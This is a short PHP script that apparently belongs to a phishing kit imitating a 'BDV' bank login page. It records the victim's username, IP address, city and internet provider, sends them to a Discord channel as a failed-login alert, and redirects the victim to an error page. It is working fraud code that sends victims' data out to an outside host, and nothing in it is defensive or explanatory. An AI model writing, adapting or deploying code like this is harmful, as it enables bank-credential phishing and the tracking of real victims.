<?php
error_reporting(0);
session_start();
include('config.php');

$nombre = isset($_SESSION['nombre']) ? $_SESSION['nombre'] : 'Desconocido';
$ip     = get_real_ip();
$loc    = get_location($ip);

enviarADiscord("❌ BDV Login — Intento Fallido", [
    "👤 Usuario"   => "``$nombre``",
    "📍 Ciudad"    => "``{$loc['linea']}``",
    "🌐 IP"        => "``{$loc['ip']}``",
    "📡 Proveedor" => "``{$loc['isp']}``",
    "⚠️ Alerta"    => "Contraseña incorrecta / Redirigido a error",
]);

header('Location: error.html');
exit();
?>
